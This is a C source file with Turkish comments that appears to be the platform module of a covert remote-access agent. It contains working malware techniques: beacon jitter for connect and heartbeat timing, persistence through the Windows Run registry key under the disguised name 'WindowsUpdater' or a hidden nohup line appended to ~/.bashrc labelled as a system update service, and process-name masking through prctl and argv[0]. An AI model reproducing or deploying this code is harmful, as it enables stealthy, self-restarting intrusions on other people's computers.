/*
 * Platform Implementasyonu
 * platform.c
 */

#include "../../include/platform.h"
#include "../../include/config.h"
#include <time.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>  
#include <errno.h>




// Rastgele bekleme (connect,heartbeat,download,upload için kullanılır)
void jitter(double min_sec,double max_sec){

    double range = max_sec - min_sec;
    double random_sec = min_sec + (range *(rand() / (RAND_MAX + 1.0)));

    usleep((useconds_t)(random_sec * 1000000));
}



int platform_init(void)
{
#ifdef _WIN32
    WSADATA wsa_data;
    int result = WSAStartup(MAKEWORD(2, 2), &wsa_data);
    if (result != 0) {
        LOG_ERROR("WSAStartup başarısız: %d", result);
        return -1;
    }
    LOG_DEBUG("Winsock başlatıldı");
#else
    #include <signal.h>
    signal(SIGPIPE, SIG_IGN);
    LOG_DEBUG("Platform başlatıldı (POSIX)");
#endif
    return 0;
}

void platform_cleanup(void)
{
#ifdef _WIN32
    WSACleanup();
    LOG_DEBUG("Winsock temizlendi");
#else
    LOG_DEBUG("Platform temizlendi");
#endif
}

int platform_get_error(void)
{
#ifdef _WIN32
    return WSAGetLastError();
#else
    return errno;
#endif
}

const char* platform_error_string(char *buffer, size_t buf_size, int error_code)
{
    if (!buffer || buf_size == 0) return "invalid buffer";

#ifdef _WIN32
    FormatMessageA(
        FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL, error_code, MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT),
        buffer, (DWORD)buf_size, NULL
    );
    size_t len = strlen(buffer);
    while (len > 0 && (buffer[len-1] == '\n' || buffer[len-1] == '\r'))
        buffer[--len] = '\0';
#else
    snprintf(buffer, buf_size, "%s", strerror(error_code));
#endif
    return buffer;
}

void platform_sleep_ms(unsigned int milliseconds)
{
#ifdef _WIN32
    Sleep(milliseconds);
#else
    usleep(milliseconds * 1000);
#endif
}
   
int platform_install_persistence(void){
  #ifdef _WIN32
  #include <windows.h>

  /* Windows Kalıcılık: Registry (Kayıt Defteri) yöntemi */
  char path[MAX_PATH];
  HKEY hKey;
  
  // 1. Kendi çalışan dosyamızın yolunu bul
  if(GetModuleFileName(NULL,path,MAX_PATH) == 0){
    return -1;
  }
  // 2. Windows'un başlangıç (Run) anahtarını aç
  const char *run_key = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
  if(RegOpenKeyExA(HKEY_CURRENT_USER, run_key, 0,KEY_SET_VALUE, &hKey) != ERROR_SUCCESS){
    return -1;
  }

  // 3. Kendimizi "WindowsUpdater" gibi masum bir isimle oraya ekle
  if (RegSetValueExA(hKey, "WindowsUpdater", 0, REG_SZ, (const BYTE*)path, strlen(path) + 1) != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        return -1;
    }
   
  RegCloseKey(hKey);
  return 0; // Başarılı!
 

  #else
  /* Linux/Mac Kalıcılık: Cron job */
  /* 1. Çalışma yolunu al */
  char path[1024];
  ssize_t len = readlink("/proc/self/exe", path, sizeof(path) - 1);
  if (len == -1) {
        return -1; // Yolu bulamadık
    }
    path[len] = '\0';
    
    // Home dizinini bul (Kullanıcının klasörü)
    const char *home = getenv("HOME");
    if (!home) return -1; 

    char bashrc_path[512];
    snprintf(bashrc_path, sizeof(bashrc_path), "%s/.bashrc", home);

    /* Önce bashrc dosyasını oku; eğer binary yolu zaten ekliyse mükerrer yazma */
    FILE *rfp = fopen(bashrc_path, "r");
    if (rfp) {
        char line[1024];
        while (fgets(line, sizeof(line), rfp)) {
            if (strstr(line, path) != NULL) {
                fclose(rfp);
                return 0; /* Zaten kurulu, tekrar ekleme */
            }
        }
        fclose(rfp);
    }

    // bashrc dosyasını append (ekleme) modunda aç
    FILE *fp = fopen(bashrc_path, "a");
    if (!fp) return -1;
    
    // Arka planda çalışması için komutu yaz
    fprintf(fp, "\n# System Update Service\n");
    fprintf(fp, "nohup %s >/dev/null 2>&1 &\n", path);
    fclose(fp);

    return 0; // Başarılı!
    
  #endif
}

unsigned int platform_get_jitter_ms(unsigned int base_ms){
    static int seeded = 0;
    if(!seeded){
       srand((unsigned int)time(NULL) ^ getpid());
        seeded = 1;
    }
    // %20'lik bir sapma payı hesapla
    unsigned int variance = (base_ms * 20) / 100;

    // -variance ile +variance arasında rastgele bir sayı üret
    int random_offset = (rand() % (variance * 2)) - variance;
    
    return base_ms + random_offset;
}

void platform_mask_process(int argc, char *argv[], const char *new_name) {
#ifndef _WIN32
    #include <sys/prctl.h>
    prctl(PR_SET_NAME, new_name, 0, 0, 0);

    if (argc > 0 && argv[0] != NULL) {
        size_t max_len = strlen(argv[0]);
        strncpy(argv[0], new_name, max_len);
    }
#endif
}